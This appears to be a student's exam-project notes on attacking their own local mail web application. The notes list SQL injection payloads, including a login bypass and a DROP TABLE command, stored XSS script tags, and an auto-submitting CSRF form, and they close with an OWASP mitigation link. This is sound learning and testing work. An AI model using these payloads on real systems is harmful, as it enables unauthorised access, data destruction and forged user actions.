# Attempt to break the application

## SQL injection

After many attempts:

- asd OR 1=1;

This does not work. 
We will try to inject some username and password.

- asd; INSERT INTO user (email, password) VALUES (seb@dev.com, asdasd);
- asd'; INSERT INTO examDB.user VALUES ("sebastian", "cavada", "seb@dev.com", "asdasd");
- asd'; INSERT INTO examDB.user VALUES ("sebastian", "cavada", "seb@dev.com", "asdasd");--

Another attempt:

- " or ""=" --> ' or ''='
- ' OR 1=1;
- admin'; DROP TABLE examDB.user; --
- ' OR 1=1 LIMIT 1 --

############### FINALLY #################

' or '1' = '1 

In this way we are bypassing the check for valid username and password. Because we are "OR-ing" everything with some always true value and just granting access this way.

## XSS reflected

For the XSS reflected I had to create a custom page for searching and then displaying the result of the search in the next page.

## XSS stored 

There are 2 main attack points to be exploited for the XSS stored. The first is in the sender mail input field. It is not validated neither sanitized, and therefore it does break security. Also the input in the registration is subject to the same problem.

<script>alert(1)</script> in the head of the mail
<script>alert(1)</script> as the name of the user

## XSRF

The idea is to send an email with a fake image loader to some victim emails. when the image is shown that will send another email to some other account in order to show some impersonification is going on.

forging the request

''' 
<html>
    <body onload="document.test.submit()">
        <form id="submitForm" class="form-resize" action="http://localhost:8080/ExamProject/SendMailServlet" method="post" name="test">
            <input type="hidden" name="email" value="seb@dev.com">
            <input type="hidden" name="password" value="null">
            <input class="single-row-input" type="email" name="receiver" placeholder="Receiver" required="" value="fake@fake.com">
            <input class="single-row-input" type="text" name="subject" placeholder="Subject" required="" value="merdeee">
            <textarea class="textarea-input" name="body" placeholder="Body" wrap="hard" required="" value="test"></textarea>
            <input type="submit" name="sent" value="Send">
        </form>
    </body>
</html>
'''

MITIGATION https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html